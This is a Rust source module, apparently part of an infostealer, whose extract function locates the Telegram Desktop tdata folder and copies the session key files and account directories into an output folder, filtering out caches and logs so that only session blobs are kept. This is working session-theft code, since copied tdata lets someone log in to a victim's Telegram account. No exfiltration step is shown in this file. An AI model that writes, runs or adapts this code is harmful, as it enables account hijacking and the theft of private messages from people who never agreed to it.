//! Telegram Desktop: filtered tdata (session blobs only, no caches).

use std::path::Path;

use crate::paths;
use crate::util;

const SMALL: u64 = 4 * 1024 * 1024;

pub fn extract(out_dir: &Path) -> u64 {
    let tdata = paths::appdata().join("Telegram Desktop\\tdata");
    if !tdata.is_dir() {
        return 0;
    }
    let dest = out_dir.join("Telegram");
    let mut total = 0;
    let Ok(entries) = std::fs::read_dir(&tdata) else { return 0 };
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        let lower = name.to_lowercase();
        let path = entry.path();
        if path.is_file() {
            if name.starts_with("key_") || name.starts_with("map") || name.starts_with("settingss") || name.starts_with("user_data") {
                total += util::copy_file(&path, &dest.join(&name), SMALL).unwrap_or(0);
            }
            continue;
        }
        if name.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit()) || lower.starts_with("user_data") {
            total += util::copy_tree(&path, &dest.join(&name), None, &["cache", "emoji", ".tmp", ".log"], SMALL, 60 * 1024 * 1024);
        }
    }
    total
}
